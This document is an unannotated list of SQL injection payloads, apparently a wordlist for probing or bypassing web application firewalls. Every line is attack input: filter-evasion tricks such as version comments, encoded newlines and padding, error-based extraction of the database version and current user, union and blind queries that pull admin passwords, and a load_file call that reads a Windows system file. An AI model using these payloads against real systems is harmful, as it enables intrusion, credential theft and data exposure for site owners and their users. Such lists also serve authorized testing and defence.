id=/*!SELECT*//*!CONCAT*/(0x7176626a71,(MID((/*!IFNULL*/(CAST(/*!CURRENT_USER*/()/*!AS*//*!CHAR*/),0x20)),1,50)),0x7170767871)
id=/**//**/union/**//**/%0A/*!SeLEct*/%0A/**/*/**//*!From*/%0A/**/user
id=0%23%0AAND%23%0A1=1
a=/*66666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666666*/&threadid=14669&action=reply&page=1%20and%201=1 and 1=1
union select (select{x user}from{1d admin}+limit+1),1
1' and if(ascii(substr((select{1d user()}),1,1))>11,sleep(1),1)
and--!!!1=- -!!!1
and--!!!1=- -!!!0
%26%261=1
%26%261=0
||1=0
extractvalue(rand(0),concat(0x0a,version()))
extractvalue(floor(0),concat(0x0a,version()))
extractvalue(rand(0),concat(0x0a,unhex(hex(user()))))
extractvalue(floor(0),concat(0x0a,unhex(hex(user()))))
extractvalue(rand(0),convert(user() using latin1))
updatexml(1,repeat(user(),2),1)
updatexml(0,concat(0xa,user()),0)
updatexml(0,lpad(.1,350,hex(hex(user()))),1)
updatexml(1,concat('/',user()),1)
validate=SEYY&action=send&comtype=comments&fid=1&isconfirm=yes&msg=90sec&typeid=0','3','4','5','0','1351739660', '0','0','0','0','0','aaaaaa'),('1544','2',@`'`,'4','5','1','1351739660', '0','0','0','0','0',(select(select passwordxxxxfromxxxadmin limit 1)))%23
validate=SEYY&action=send&comtype=comments&fid=1&isconfirm=yes&msg=90sec&typeid=0','3','4','5','0','1351739660', '0','0','0','0','0','aaaaaa'),('1544','2',@`'`,'4','5','1','1351739660', '0','0','0','0','0',(select(select password from%a0admin limit 1)))%23
(select(select{x pwd}from{x %23@__admin}+limit+1)
validate=SEYY&action=send&comtype=comments&fid=1&isconfirm=yes&msg=90sec&typeid=0','3','4','5','0','1351739660', '0','0','0','0','0','aaaaaa'),('1534','2',@`'`,'4','5','1','1351739660', '0','0','0','0','0','x' update(select(select{x%0acomment}from{x%0aguestbook}limit 1))%23
select{x%0acomment}from{x%0aguestbook}limit 1
id=4+and%23fuck%0a1=2+union+%23qa%0Aselect+1,2,3,4,5,6,7,8,9,10
id=4+and%23fuck%0a1=2+union+%23qa%0Aselect+1,(load_file(0x433a5c57494e444f57535c73797374656d33325c647269766572735c6574635c686f737473)),3,4,5,6,7,8,9,10
union /*!50000select/*!*/ name from test#
validate=SEYY&action=send&comtype=comments&fid=1&isconfirm=yes&msg=90sec&typeid=0','3','4','5','0','1351739660', '0','0','0','0','0','aaaaaa'),('1534','2',@`'`,'4','5','1','1351739660', '0','0','0','0','0',(select(select{x pwd}from{x %23@__admin}+limit+1)))%23
validate=SEYY&action=send&comtype=comments&fid=1&isconfirm=yes&msg=90sec&typeid=0','3','4','5','0','1351739660', '0','0','0','0','0','aaaaaa'),('1534','2',@`'`,'4','5','1','1351739660', '0','0','0','0','0','x' update (select(select{x pwd}from{x %23@__admin}+limit+1)))%23
insert into users (user_id,first_name) values(18,(select(select{x name}from{x guestbook}limit 1)))#test
select{x pwd}from{x %23@admin}limit 1)
sql=select%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%2a%20from%20manager
id=08Eunion select
id=08Eunion select 1,2,3%23
id=08Eunion select user fr1om/*./*/admin%23
id=8E0union/*.1*/select{x user}from{x users}%23
d=1 union/*.1*/select user from%a0admin%23
id=49 %u0061nd 1=1
id=49 %u0061nd 1=2
id=49 %u0061nd 1=2 un%u0069on se%u006c%u0065ct 1,2,3,4,5 from admin
	
'''
